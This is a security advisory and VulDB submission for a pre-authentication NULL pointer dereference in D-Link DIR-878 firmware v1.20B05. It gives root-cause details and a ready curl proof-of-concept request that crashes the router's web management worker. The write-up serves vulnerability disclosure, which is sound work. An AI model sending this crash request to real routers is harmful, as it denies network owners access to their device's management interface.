# [CVE-TBD] D-Link DIR-878 A1 1.20B05 NULL Pointer Dereference (CWE-476)

## VulDB Submission Fields

- Vendor: D-Link
- Product: DIR-878 A1
- Version or Commit: 1.20B05
- Vulnerability: NULL Pointer Dereference (CWE-476)
- Advisory / Exploit URL: replace this with the URL of this directory after copying it to your public repository
- Description:

```
A NULL pointer dereference vulnerability was discovered in D-Link DIR-878 (REV A) firmware v1.20B05. The GetCAPTCHAsetting HNAP handler in bin/prog.cgi (0x436158) executes strcpy(malloc(0xb), uid) when registering a new uid; when the request carries no Cookie header at all, the cookie parser (0x424610) leaves uid NULL and strcpy reads from address 0, causing an immediate SIGSEGV. The endpoint serves the login page and requires no authentication. Reproduction: curl -X POST /HNAP1/ with SOAPAction GetCAPTCHAsetting and an empty SOAP body returns HTTP 500 and kills the FastCGI worker (core dump attributed to prog.cgi), while the identical request with any Cookie header returns 200 OK. An unauthenticated adjacent-network attacker can repeatedly crash the web management interface with a single trivial request (denial of service). Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H (6.5).
```

---

## Technical Disclosure

# CVE-TBD: D-Link DIR-878 GetCAPTCHAsetting Missing Cookie NULL Pointer Dereference (Pre-authentication DoS)

## Summary

A NULL pointer dereference vulnerability was discovered in D-Link DIR-878 (REV A) firmware
v1.20B05. The `GetCAPTCHAsetting` HNAP handler in `bin/prog.cgi` executes
`strcpy(malloc(0xb), uid)` when registering a new uid. When the request carries **no Cookie
header at all**, the cookie parser leaves `uid = NULL`, and `strcpy` reads from address 0,
causing an immediate SIGSEGV. `GetCAPTCHAsetting` serves the login page and is reachable without
any authentication — a remote, unauthenticated attacker can repeatedly crash the web management
FastCGI worker with a single trivial request.

## Affected Product

- Vendor: D-Link
- Product: DIR-878, Hardware Revision A
- Firmware: v1.20B05 (verified). The product is EoL/EoS; later v1.30B08 hotfix builds share the
 same HNAP codebase lineage but were not individually re-verified.

## Vulnerability Details

- Type: NULL Pointer Dereference — CWE-476
- Component: `bin/prog.cgi`, `GetCAPTCHAsetting` handler at 0x436158; cookie parser at 0x424610

### Root Cause

```c
uid = parse_cookie_uid(); /* FUN_00424610: returns NULL when no Cookie header is present */
...
char *p = malloc(0xb);
strcpy(p, uid); /* uid == NULL → read from address 0 → SIGSEGV */
```

There is no NULL check between parsing and the copy. This is an independent defect on the same
`strcpy` line as the heap overflow in advisory 01 (which is triggered by an *over-long* uid);
here the trigger is the *absence* of the Cookie header.

| | Advisory 01 (heap overflow) | This advisory (NULL deref) |
|---|---|---|
| Defect | missing length check | missing NULL check |
| Trigger | `Cookie: uid=<very long>` | no Cookie header (or empty Cookie) |
| CWE | CWE-787/122 | CWE-476 |
| Consequence | heap metadata corruption | immediate crash |

## Proof of Concept (non-destructive)

```bash
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://<router>/HNAP1/ \
 -H "Content-Type: text/xml" \
 -H 'SOAPACTION: "http://purenetworks.com/HNAP1/GetCAPTCHAsetting"' \
 --data-binary '<?xml version="1.0" encoding="utf-8"?><soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><GetCAPTCHAsetting xmlns="http://purenetworks.com/HNAP1/"></GetCAPTCHAsetting></soap:Body></soap:Envelope>'
# Observed: 500 (prog.cgi crash; lighttpd log records FastCGI worker death + core dump)

# Control group — add any Cookie:
curl -s -o /dev/null -w "%{http_code}\n" -X POST http://<router>/HNAP1/ \
 -H "Content-Type: text/xml" \
 -H 'SOAPACTION: "http://purenetworks.com/HNAP1/GetCAPTCHAsetting"' \
 -H "Cookie: uid=ab12" \
 --data-binary '<same body>'
# Observed: 200 OK
```

The differential (no Cookie → 500/crash; with Cookie → 200) was dynamically reproduced, with a
163 MB core dump attributed to `prog.cgi`.

**Cleanup:** none required; the FastCGI worker is restarted automatically and nothing is written
to configuration or flash.

## Impact

- Attacker profile: unauthenticated, adjacent network (trivially exploitable — a single curl).
- Proven impact: pre-authentication crash of the web management handler; repeated requests keep
 the management interface suppressed (denial of service).

## CVSS 3.1

`CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` — **6.5** (Medium)

Scored on the proven pre-authentication crash (DoS).

## Proof of Concept

See `poc-request.txt` in this directory.
